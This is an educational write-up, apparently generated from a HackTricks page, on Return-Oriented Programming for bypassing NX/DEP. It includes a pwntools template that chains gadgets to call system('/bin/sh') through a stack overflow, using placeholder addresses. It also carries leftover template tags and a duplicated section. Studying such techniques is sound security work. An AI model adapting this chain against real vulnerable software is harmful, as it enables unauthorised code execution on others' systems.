# ROP - Return Oriented Programing

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-6F6FAF5CF41F0BCA`
> Repository: shishirsub10/hacktricks
> Original path: binary-exploitation/rop-return-oriented-programing/README.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/binary-exploitation/rop-return-oriented-programing/README.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** Unknown
**Difficulty:** 

## Description

Return-Oriented Programming (ROP) is an advanced exploitation technique used to circumvent security measures like No-Execute (NX) or Data Execution Prevention (DEP). Instead of injecting and executing shellcode, an attacker leverages pieces of code already present in the binary or in loaded libraries, known as "gadgets". Each gadget typically ends with a ret instruction and performs a small operation, such as moving data between registers or performing arithmetic operations. By chaining these gadgets together, an attacker can construct a payload to perform arbitrary operations, effectively bypassing NX/DEP protections.

## Concept

Return-Oriented Programming (ROP) is an advanced exploitation technique used to circumvent security measures like No-Execute (NX) or Data Execution Prevention (DEP). Instead of injecting and executing shellcode, an attacker leverages pieces of code already present in the binary or in loaded libraries, known as "gadgets". Each gadget typically ends with a ret instruction and performs a small operation, such as moving data between registers or performing arithmetic operations. By chaining these gadgets together, an attacker can construct a payload to perform arbitrary operations, effectively bypassing NX/DEP protections.

## Objective

Reproduce the documented solution for ROP - Return Oriented Programing and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Notice that ROP is just a technique in order to execute arbitrary code. Based in ROP a lot of Ret2XXX techniques were developed:
- Ret2lib: Use ROP to call arbitrary functions from a loaded library with arbitrary parameters (usually something like system('/bin/sh').
- {% content-ref url="ret2lib/" %}
- ret2lib
- {% endcontent-ref %}
- Ret2Syscall: Use ROP to prepare a call to a syscall, e.g. execve, and make it execute arbitrary commands.
- {% content-ref url="rop-syscall-execv/" %}
- rop-syscall-execv

## Tools

python, pwntools

## Phases

### analysis: **ROP Chain**

Below is an example using pwntools to set up and execute a ROP chain aiming to execute system('/bin/sh') on x64: In this example: We utilize the pop rdi; ret gadget to set RDI to the address of "/bin/sh". We directly jump to system() after setting RDI, with system()'s address in the chain. ret_gadget is used for alignment if the target environment requires it, which is more common in x64 to ensure proper stack alignment before calling functions.

```python
from pwn import *

# Assuming we have the binary's ELF and its process
binary = context.binary = ELF('your_binary_here')
p = process(binary.path)

# Find the address of the string "/bin/sh" in the binary
bin_sh_addr = next(binary.search(b'/bin/sh\x00'))

# Address of system() function (hypothetical value)
system_addr = 0xdeadbeefdeadbeef

# Gadgets (hypothetical values)
pop_rdi_gadget = 0xcafebabecafebabe  # pop rdi; ret
ret_gadget = 0xdeadbeefdeadbead     # ret gadget for alignment, if necessary

# Construct the ROP chain
rop_chain = [
    ret_gadget,        # Alignment gadget, if needed
    pop_rdi_gadget,    # pop rdi; ret
    bin_sh_addr,       # Address of "/bin/sh" string goes here, as the argument to system()
    system_addr        # Address of system(). Execution will continue here.
]

# Flatten the rop_chain for use
rop_chain = b''.join(p64(addr) for addr in rop_chain)

# Send ROP chain
## offset is the number of bytes required to reach the return address on the stack
payload = fit({offset: rop_chain})
p.sendline(payload)
p.interactive()
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `binary-exploitation/rop-return-oriented-programing/README.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/binary-exploitation/rop-return-oriented-programing/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
